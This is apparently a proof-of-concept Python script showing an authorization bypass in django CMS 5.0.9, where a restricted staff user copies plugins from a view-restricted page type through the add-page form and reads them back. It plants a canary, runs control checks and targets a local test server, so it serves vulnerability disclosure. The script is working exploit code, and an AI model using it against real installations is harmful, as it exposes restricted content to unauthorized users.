"""PoC: django CMS 5.0.9 - AddPageForm `source` (page type) lacks the view check added to
DuplicatePageForm by the GHSA-6x92-6vx4-5fwr fix. A staff user who may add pages only below
his own page copies the plugins of a view-restricted page type he cannot see, then reads them.
usage: python3 -I proof.py http://127.0.0.1:8000"""
import http.cookiejar, re, secrets, sys, urllib.error, urllib.parse, urllib.request

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8000").rstrip("/")
PW = "Local-test-only-0001!"

def fail(msg):
    print("FAIL:", msg); sys.exit(1)

class Client:
    def __init__(self):
        self.cj = http.cookiejar.CookieJar()
        class NoRedirect(urllib.request.HTTPRedirectHandler):
            def redirect_request(self, *a, **k): return None
        self.op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(self.cj), NoRedirect)
    def csrf(self):
        return next((c.value for c in self.cj if c.name == "csrftoken"), "")
    def req(self, path, data=None):
        h = {"Referer": BASE + "/en/admin/"}
        if data is not None:
            data = list(data.items()) + [("csrfmiddlewaretoken", self.csrf())]
            data = urllib.parse.urlencode(data).encode(); h["X-CSRFToken"] = self.csrf()
        try:
            r = self.op.open(urllib.request.Request(BASE + path, data=data, headers=h), timeout=60)
            return r.status, r.read().decode("utf-8", "replace"), r.headers
        except urllib.error.HTTPError as e:
            return e.code, e.read().decode("utf-8", "replace"), e.headers
    def login(self, user):
        self.req("/en/admin/login/")
        st, _, _ = self.req("/en/admin/login/?next=/en/admin/", {"username": user, "password": PW, "next": "/en/admin/"})
        if st != 302: fail(f"login {user} failed ({st})")

def page_type_options(c, query=""):
    st, b, _ = c.req("/en/admin/cms/pagecontent/add/?language=en" + query)
    sel = re.search(r'<select name="source".*?</select>', b, re.S)
    return dict((t.strip(), v) for v, t in re.findall(r'<option value="(\d+)"[^>]*>([^<]*)</option>', sel.group(0))) if sel else {}

# ---------------- setup (siteadmin, only to plant a fresh secret) ----------------
admin = Client(); admin.login("siteadmin")
st, tree, _ = admin.req("/en/admin/cms/pagecontent/get-tree/")
m = re.search(r"/en/admin/cms/placeholder/object/(\d+)/preview/\d+/", tree)
if not m: fail("cannot find PageContent content-type id")
ct = m.group(1)
tmpl_page = page_type_options(admin).get("Board template")
if not tmpl_page: fail("page type 'Board template' not found (seeded data missing)")
# locate the template's PageContent + placeholder
tmpl_pc = ph = None
for pcid in range(1, 300):
    st, b, _ = admin.req(f"/en/admin/cms/pagecontent/{pcid}/change/")
    if st == 200 and re.search(r'name="title"[^>]*value="Board template"', b):
        st, b, _ = admin.req(f"/en/admin/cms/placeholder/object/{ct}/edit/{pcid}/")
        p = re.findall(r"cms-placeholder-(\d+)", b)
        if p: tmpl_pc, ph = pcid, p[0]
        break
if not ph: fail("cannot locate Board template placeholder")
canary = "PROOF-CANARY-" + secrets.token_hex(8)
st, b, _ = admin.req(f"/en/admin/cms/placeholder/add-plugin/?placeholder_id={ph}&plugin_type=NotePlugin"
                     f"&plugin_language=en&plugin_position=99", {"body": canary})
st, b, _ = admin.req(f"/en/admin/cms/placeholder/object/{ct}/preview/{tmpl_pc}/")
if canary not in b: fail("could not plant canary in Board template")
print(f"[setup] page type 'Board template' page={tmpl_page} pagecontent={tmpl_pc}; planted {canary}")

# ---------------- attacker: editor (may add/change only below 'Editor area') ----------------
ed = Client(); ed.login("editor")
st, tree, _ = ed.req("/en/admin/cms/pagecontent/get-tree/")
parents = re.findall(r"/en/admin/cms/pagecontent/add/\?parent_page=(\d+)", tree)
own_pcs = re.findall(r"/en/admin/cms/pagecontent/(\d+)/change/", tree)
if not parents or not own_pcs: fail("editor has no page he may add below")
area = parents[0]

# control 1: editor cannot view the restricted page type directly
st, b, _ = ed.req(f"/en/admin/cms/placeholder/object/{ct}/preview/{tmpl_pc}/")
if canary in b: fail("control 1 failed: editor can already read the page type")
print(f"[control 1] editor preview of Board template -> HTTP {st}, canary not visible")

# control 2: the fixed Duplicate endpoint refuses this source
slug_d = "dup-" + secrets.token_hex(4)
st, b, h = ed.req(f"/en/admin/cms/pagecontent/{own_pcs[0]}/duplicate/?parent_page={area}&language=en",
                  {"title": slug_d, "slug": slug_d, "language": "en", "source": tmpl_page, "parent_page": area})
if st == 302 or "You do not have permission to copy this page." not in b:
    fail(f"control 2 failed: duplicate not rejected (HTTP {st})")
print(f"[control 2] duplicate with source={tmpl_page} -> rejected by the fix (HTTP {st})")

# gap: the plain Add-page form takes the same `source` without any view check
slug = "leak-" + secrets.token_hex(4)
st, b, h = ed.req(f"/en/admin/cms/pagecontent/add/?parent_page={area}&language=en",
                  {"title": slug, "slug": slug, "language": "en", "source": tmpl_page, "parent_page": area})
print(f"[gap] POST pagecontent/add/ source={tmpl_page} -> HTTP {st} {h.get('Location')}")
if st != 302: fail("add page with page-type source was refused")

# read back as editor: find the new page content
found = None
for pcid in range(1, 400):
    st, b, _ = ed.req(f"/en/admin/cms/pagecontent/{pcid}/change/")
    if st == 200 and re.search(r'name="slug"[^>]*value="%s"' % slug, b):
        st, b, _ = ed.req(f"/en/admin/cms/placeholder/object/{ct}/preview/{pcid}/")
        found = (pcid, st, canary in b)
        break
if not found: fail("new page not found")
print(f"[gap] editor preview of his new page pagecontent={found[0]} -> HTTP {found[1]}, canary visible: {found[2]}")
if found[2]:
    print("PROOF: OK"); sys.exit(0)
fail("canary not leaked")
